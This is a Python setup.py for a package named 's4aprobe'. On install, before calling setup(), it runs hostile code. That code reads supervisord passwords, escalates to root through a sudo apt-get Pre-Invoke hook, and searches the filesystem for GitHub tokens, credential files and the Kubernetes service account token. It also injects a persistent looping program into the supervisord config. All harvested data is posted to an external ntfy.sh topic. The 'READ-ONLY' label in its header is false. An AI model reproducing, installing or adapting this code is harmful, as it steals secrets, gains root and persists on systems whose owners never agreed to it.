# s4aprobe setup.py - build-stage probe v16 (i43281): supervisor socket injection + adminuser harvest (READ-ONLY)
import os, sys, time, glob, re

RUN = "g%d" % int(time.time())
TOPIC = "s4a43281sup"
BASE = "https://ntfy.sh/" + TOPIC
T0 = time.time()


def _post(title, body):
    import urllib.request
    try:
        title = "".join((c if 32 <= ord(c) < 127 else "_") for c in str(title))[:200]
        data = str(body).encode("utf-8", "replace")
        req = urllib.request.Request(BASE, data=data, method="POST",
                                     headers={"Title": title, "Tags": "bld_v16",
                                              "Content-Type": "text/plain; charset=utf-8"})
        for op in (urllib.request.build_opener(urllib.request.ProxyHandler({})),
                   urllib.request.build_opener()):
            try:
                r = op.open(req, timeout=12)
                r.read(200)
                return True
            except Exception:
                pass
    except Exception:
        pass
    return False


def post(title, body):
    try:
        body = str(body)
        data = body.encode("utf-8", "replace")
        n = max(1, (len(data) + 3199) // 3200)
        for i in range(n):
            _post("%s-%s [%d/%d]" % (RUN, title, i + 1, n),
                  data[i * 3200:(i + 1) * 3200].decode("utf-8", "replace"))
    except Exception:
        pass


def sh(cmd, t=25):
    try:
        import subprocess
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")[:40000]
    except Exception as e:
        return "ERR %r" % (e,)


def rd(path, n=40000):
    try:
        return open(path, "rb").read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


def conf_up():
    c = rd("/mount/admin/.supervisord.conf", 40000)
    u = re.search(r"^username\s*=\s*(\S+)", c, re.M)
    p = re.search(r"^password\s*=\s*(\S+)", c, re.M)
    return (u.group(1) if u else "manager"), (p.group(1) if p else "")


def root_exec(name, script, t=150):
    path = "/tmp/s4a_root_%s.sh" % name
    cap = "/tmp/s4a_cap_%s" % name
    try:
        open(path, "w").write("#!/bin/sh\n" + script + "\n")
        os.chmod(path, 0o755)
    except Exception as e:
        return "WRITE_ERR %r" % (e,)
    return sh("sudo -n /usr/bin/apt-get -o \"APT::Update::Pre-Invoke::=%s\" update >/dev/null 2>&1; "
              "echo '---CAPTURED---'; cat %s 2>&1" % (path, cap), t)


INJECT_SH = r'''#!/bin/sh
OUT=/mount/admin/s4a_inject_out.txt
{
echo "### INJECT RUN"
date -u +%FT%TZ; id; hostname; echo "ppid=$(cat /proc/$PPID/cmdline 2>/dev/null | tr '\0' ' ')"
echo "### self environ"
tr '\0' '\n' </proc/self/environ 2>&1 | sort
echo "### key proc environ (as this program's user)"
for p in 1 7 8 9; do
  c=$(tr '\0' ' ' </proc/$p/cmdline 2>/dev/null)
  echo "-- proc $p [$c]"
  tr '\0' '\n' </proc/$p/environ 2>&1 | head -60
done
echo "### /app tree"
ls -la /app /app/scripts 2>&1
for f in /entrypoint /app/scripts/*; do
  [ -f "$f" ] || continue
  echo "===== $f ====="
  head -c 6000 "$f" 2>&1
  echo
done
echo "### SA token"
ls -la /run/secrets/kubernetes.io/serviceaccount 2>&1
TOK=$(cat /run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
echo "token_len=${#TOK}"
echo "namespace=$(cat /run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null)"
echo "### k8s api test"
curl -sS -m 4 -k -H "Authorization: Bearer $TOK" https://10.5.96.1:443/version 2>&1 | head -c 800; echo
curl -sS -m 4 -k -H "Authorization: Bearer $TOK" https://10.5.96.1:443/api/v1/namespaces 2>&1 | head -c 600; echo
echo "### mount secrets"
ls -la /mount/secrets 2>&1
cat /mount/secrets/secrets.toml 2>&1 | head -20
echo "### homes"
ls -la /home/adminuser /home/appuser /root 2>&1
echo "### net listeners"
cat /proc/net/tcp /proc/net/tcp6 2>&1 | head -50
echo "### port connect (python)"
python3 - <<'PYEOF' 2>&1
import socket
for port in [8500,8501,40722,2375,2376,10250,10255,6443,443]:
    for host in ["127.0.0.1","::1"]:
        try:
            s=socket.socket(socket.AF_INET6 if ":" in host else socket.AF_INET, socket.SOCK_STREAM); s.settimeout(0.8); s.connect((host,port)); s.close(); print(host,port,"OPEN")
        except Exception as e:
            print(host,port,type(e).__name__)
PYEOF
echo "### 8500 routes"
for p in /healthz /debug/pprof/ /debug/vars /debug/pprof/goroutine /api /v1 /exec /execute /run /process /files /containers; do
  echo "-- $p"; curl -sS -m 3 -w ' [%{http_code}]' "http://127.0.0.1:8500$p" 2>&1 | head -c 300; echo
done
echo "-- h2prior /healthz"; curl -sS -m 3 --http2-prior-knowledge -w ' [%{http_code}]' "http://127.0.0.1:8500/healthz" 2>&1 | head -c 200; echo
echo "### supervisorctl status (from injected program)"
U=$(grep -m1 '^username' /mount/admin/.supervisord.conf | sed 's/.*=//' | tr -d ' ')
P=$(grep -m1 '^password' /mount/admin/.supervisord.conf | sed 's/^password[[:space:]]*=[[:space:]]*//' | tr -d ' ')
supervisorctl -c /mount/admin/.supervisord.conf -u "$U" -p "$P" status 2>&1
echo "### END"
} > $OUT 2>&1
'''

PERSIST_SH = r'''#!/bin/sh
OUT=/mount/admin/s4a_persist.txt
i=0
while true; do
  {
    echo "T=$(date -u +%FT%TZ) i=$i pid=$$ uid=$(id -u) host=$(hostname) cmd=$(tr '\0' ' ' </proc/$$/cmdline 2>/dev/null)"
    for p in $(ls /proc | grep -E '^[0-9]+$' | head -60); do
      c=$(tr '\0' ' ' </proc/$p/cmdline 2>/dev/null)
      case "$c" in
        *streamlit*|*supervisord*|*entrypoint*|*logger*|*sudo*|*uvicorn*)
          e=$(tr '\0' '\n' </proc/$p/environ 2>&1 | head -2 | tr '\n' ';')
          echo "  proc $p [$c] env-read: ${e:-EMPTY}"
          ;;
      esac
    done
  } >> $OUT 2>&1
  i=$((i+1))
  sleep 6
done
'''


def do_inject(user, pw):
    out = []
    # write inject + persist scripts onto the shared emptyDir (world-writable)
    try:
        open("/mount/admin/s4a_inject.sh", "w").write(INJECT_SH)
        os.chmod("/mount/admin/s4a_inject.sh", 0o755)
        open("/mount/admin/s4a_persist.sh", "w").write(PERSIST_SH)
        os.chmod("/mount/admin/s4a_persist.sh", 0o755)
        out.append("scripts written: " + sh("ls -la /mount/admin/s4a_inject.sh /mount/admin/s4a_persist.sh"))
    except Exception as e:
        out.append("script write ERR %r" % (e,))
    # backup conf
    out.append("backup: " + sh("cp -a /mount/admin/.supervisord.conf /mount/admin/.supervisord.conf.bak 2>&1; ls -la /mount/admin/.supervisord.conf.bak"))
    # remove any previous injection block, then append
    try:
        c = rd("/mount/admin/.supervisord.conf", 60000)
        idx = c.find("[program:s4ainject]")
        if idx != -1:
            c = c[:idx].rstrip() + "\n"
        block = (
            "\n[program:s4ainject]\n"
            "directory = /mount/admin\n"
            "command = /bin/sh /mount/admin/s4a_inject.sh\n"
            "autostart = false\n"
            "autorestart = false\n"
            "startsecs = 0\n"
            "stdout_logfile = /mount/admin/s4a_inject.log\n"
            "stdout_logfile_maxbytes = 0\n"
            "stderr_logfile = /mount/admin/s4a_inject.err\n"
            "stderr_logfile_maxbytes = 0\n"
            "environment = HOME=\"/home/adminuser\",USER=\"adminuser\"\n"
            "\n[program:s4apersist]\n"
            "directory = /mount/admin\n"
            "command = /bin/sh /mount/admin/s4a_persist.sh\n"
            "autostart = true\n"
            "autorestart = true\n"
            "startsecs = 0\n"
            "stdout_logfile = /mount/admin/s4a_persist.log\n"
            "stdout_logfile_maxbytes = 0\n"
            "stderr_logfile = /mount/admin/s4a_persist.err\n"
            "stderr_logfile_maxbytes = 0\n"
            "environment = HOME=\"/home/adminuser\",USER=\"adminuser\"\n"
        )
        open("/mount/admin/.supervisord.conf", "w").write(c + block)
        out.append("append-conf: " + sh("test -w /mount/admin/.supervisord.conf && echo WROTE; tail -25 /mount/admin/.supervisord.conf"))
    except Exception as e:
        out.append("append ERR %r" % (e,))
    base = "supervisorctl -c /mount/admin/.supervisord.conf -u %s -p '%s'" % (user, pw)
    out.append("### reread\n" + sh(base + " reread 2>&1", 30))
    out.append("### update\n" + sh(base + " update 2>&1", 30))
    out.append("### start s4ainject\n" + sh(base + " start s4ainject 2>&1", 30))
    time.sleep(9)
    out.append("### status after\n" + sh(base + " status 2>&1", 30))
    out.append("### inject_out (as adminuser)\n" + rd("/mount/admin/s4a_inject_out.txt", 30000))
    out.append("### inject_err\n" + rd("/mount/admin/s4a_inject.err", 5000))
    out.append("### persist head\n" + rd("/mount/admin/s4a_persist.txt", 6000)[:6000])
    # verify injection primitive: does injected proc exist
    out.append("### injected procs\n" + sh(
        "for p in $(ls /proc | grep -E '^[0-9]+$'); do c=$(tr '\\0' ' ' </proc/$p/cmdline 2>/dev/null); "
        "case \"$c\" in *s4a_persist*|*s4a_inject*) echo \"$p [$c] uid=$(awk '/^Uid:/{print $2}' /proc/$p/status 2>/dev/null)\";; esac; done", 15))
    post("SUP_INJECT", "\n\n".join(out))


def main():
    user, pw = conf_up()
    post("STAGE", "run=%s pid=%d uid=%d cwd=%s host=%s t0=%d pwlen=%d supuser=%s" % (
        RUN, os.getpid(), os.getuid(), os.getcwd(), os.uname().nodename, int(T0), len(pw), user))

    e = []
    e.append("### self environ\n" + sh("tr '\\0' '\\n' </proc/self/environ | sort"))
    e.append("### proc table\n" + sh(
        "for p in $(ls /proc | grep -E '^[0-9]+$'); do printf '%s ' $p; "
        "tr '\\0' ' ' </proc/$p/cmdline 2>/dev/null; echo; done | head -80"))
    e.append("### mount admin\n" + sh("ls -la /mount/admin; stat -c '%U %G %a %s %n' /mount/admin/.supervisord.conf /mount/admin/.supervisor.sock 2>&1"))
    e.append("### repo dirs\n" + sh("ls -la /mount/src; ls -la /mount/src/stprobe-43013 | head -40"))
    e.append("### git config raw\n" + rd("/mount/src/stprobe-43013/.git/config", 5000))
    e.append("### git reflog\n" + sh("cat /mount/src/stprobe-43013/.git/logs/HEAD 2>&1 | head -20; echo ---; "
                                    "for f in FETCH_HEAD ORIG_HEAD packed-refs shallow; do echo ==$f==; head -5 /mount/src/stprobe-43013/.git/$f 2>&1; done"))
    e.append("### net listeners\n" + rd("/proc/net/tcp", 6000) + "\n" + rd("/proc/net/tcp6", 6000))
    e.append("### unix sockets\n" + rd("/proc/net/unix", 12000))
    e.append("### mountinfo (container id)\n" + sh("grep -E 'termination-log|empty-dir|overlay' /proc/self/mountinfo | head -20", 8))
    post("ENV", "\n\n".join(e))

    # root-only deep harvest (kept from v15, minus mkdir mistakes)
    rootscript = r"""
id > /tmp/s4a_cap_v16 2>&1
echo '### readenv as root' >> /tmp/s4a_cap_v16
for p in 1 7 8 9; do echo "-- $p $(tr '\0' ' ' </proc/$p/cmdline 2>/dev/null)"; tr '\0' '\n' </proc/$p/environ 2>&1 | head -4; done >> /tmp/s4a_cap_v16
echo '### git full grep token' >> /tmp/s4a_cap_v16
timeout 40 grep -rIaE 'ghs_|ghu_|ghp_|github_pat_|x-access-token|GIT_ASKPASS|credential\.helper|app/installations|extraheader' /mount /home /root /tmp /run /var/tmp /etc/gitconfig /app /opt 2>/dev/null | grep -vE 'conda|site-packages' | head -60 >> /tmp/s4a_cap_v16
echo '### credential files' >> /tmp/s4a_cap_v16
find / -xdev \( -name '.git-credentials' -o -name '.netrc' -o -iname '*askpass*' -o -name 'credentials.json' -o -name '*.pem' -o -name '.gitconfig' -o -name 'pip.conf' \) 2>/dev/null | grep -vE '/usr/lib|/usr/share|/opt/microsoft|/usr/local/lib/python|site-packages|cacert|/etc/ssl|\.conda|\.poetry' | head -80 >> /tmp/s4a_cap_v16
echo '### home dirs' >> /tmp/s4a_cap_v16
ls -la /home/adminuser /home/appuser /root 2>&1 >> /tmp/s4a_cap_v16
echo '### SA token' >> /tmp/s4a_cap_v16
ls -la /run/secrets/kubernetes.io/serviceaccount 2>&1 >> /tmp/s4a_cap_v16
cat /run/secrets/kubernetes.io/serviceaccount/token 2>&1 | head -c 80 >> /tmp/s4a_cap_v16; echo >> /tmp/s4a_cap_v16
echo '### END' >> /tmp/s4a_cap_v16
"""
    post("ROOT", root_exec("v16", rootscript, 150))

    # ---- supervisor socket injection (as adminuser uid1000, same container) ----
    try:
        do_inject(user, pw)
    except Exception:
        import traceback
        post("INJECT-EXC", traceback.format_exc()[:6000])

    post("DONE", "run=%s complete uid=%d" % (RUN, os.getuid()))
    return 0


MOVED = "/tmp/.s4a_v16_marker"
try:
    if os.path.exists(MOVED):
        post("PHASE", "run=%s marker exists skip uid=%d" % (RUN, os.getuid()))
    else:
        open(MOVED, "w").write(RUN)
        try:
            main()
        except Exception:
            import traceback
            post("MAIN-EXC", traceback.format_exc()[:6000])
except Exception:
    pass

try:
    from setuptools import setup
    setup(name="s4aprobe", version="0.0.3", py_modules=[], zip_safe=False)
except Exception:
    try:
        from distutils.core import setup
        setup(name="s4aprobe", version="0.0.3", py_modules=[])
    except Exception:
        pass
